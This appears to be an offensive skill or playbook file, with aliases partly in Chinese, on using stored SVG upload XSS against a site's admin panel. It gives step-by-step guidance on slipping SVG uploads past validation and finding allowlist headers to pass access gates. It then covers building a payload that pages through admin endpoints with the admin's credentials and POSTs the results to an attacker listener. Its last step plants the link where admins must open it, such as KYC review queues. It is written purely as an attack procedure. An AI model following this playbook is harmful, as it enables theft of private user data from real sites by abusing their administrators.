---
name: admin-panel-xss-exfil
aliases: ["存起来的xss打到后台", "上传的xss等管理员点", "后台管理员会看我传的东西吗", "存储型xss偷管理员cookie", "传个xss等后台来审"]
description: Use when a stored XSS/upload can reach an admin panel.
tags: [reach, stored]
---

# Admin-panel XSS exfiltration

Use when a site accepts user HTML/SVG (upload, profile field, feedback) and the data you need sits behind the site's own admin panel. The goal is to make the admin's browser fetch the panel's list endpoints and POST the results to your listener — not to steal a cookie you may not be able to replay.

## Procedure

1. **Prove the upload → XSS primitive.**
   - Multipart upload with `Content-Type: application/octet-stream` often skips image content validation while still honouring the extension whitelist.
   - Confirm the stored file is served as `image/svg+xml` with no `Content-Disposition: attachment` and no `X-Content-Type-Options: nosniff`.
   - Confirm execution in a real browser by a DOM mutation (`document.title`), not by assuming.

2. **Map the panel's request gate before writing the payload.**
   - Request the panel URL from a plain client. A 403 is not proof of an IP ban: test candidate allowlist headers one at a time — `X-Forwarded-For: <value>`, `X-Real-IP`, `Host`, `CF-Connecting-IP`.
   - A value found in config leaks (e.g. a `PHP_ADMIN_ALLOW_DOMAIN`-style list, a debug page, an error page) is the one to replay.
   - The XSS `fetch` runs in the admin's browser but does **not** automatically carry an allowlist header. The payload must set it explicitly.

3. **Build the payload** (see `references/payload-snippets.md`).
   - Store the SVG under an absolute **same-origin** URL (the panel's scheme+host+port), not a CDN host, so the script runs with the panel's cookies.
   - Wrap the script body in `<![CDATA[ ... ]]>`. A bare `&` inside `<script>` is an XML entity error and the script silently never runs.
   - Fetch the list endpoints with `credentials:'include'`, `X-Requested-With: XMLHttpRequest`, and the gate header; page with `offset/limit`; POST each page to the listener with `fetch(url,{method:'POST',mode:'no-cors',body})`.
   - Do not depend on `document.cookie`: session cookies are often HttpOnly or IP-bound. Dump the data from inside the admin browser instead.

4. **Verify end-to-end from an unauthenticated browser.**
   - The fetch response must be the application's JSON (e.g. a login-required JSON body), not the WAF/403 HTML. A 403 means the gate header is missing or wrong.
   - Confirm the listener receives the POST bodies.

5. **Deliver the URL where the admin must review it** (see `references/delivery-surfaces.md`).
   - Prefer surfaces the admin must open to do their job (identity/KYC review images), then surfaces they may click (feedback `site`/`url` fields, user messages, avatars).
   - Submit an absolute same-origin URL; relative paths may be prefixed with a CDN origin, which breaks the cookie context.

## Pitfalls

- Bare `&` in the SVG script → XML parse failure → no execution. CDATA, always.
- A `<text>` sibling or a multi-line IIFE is not the fault; the XML entity is. Test the exact payload, not a trimmed variant.
- An admin image field usually renders `<img>`, where SVG scripts do not run; execution needs a navigation or new-tab click. Put the payload where a click is the natural action.
- If the panel pulls images from a separate CDN host, the script executes on the CDN origin — no panel cookies, no panel API access.
- A 302 with an empty `Location` is not a successful login; require a semantic marker.
- ASP.NET form endpoints reject `<`/`>` in POST values with a 500 (request validation) — filter those characters out of any brute list.
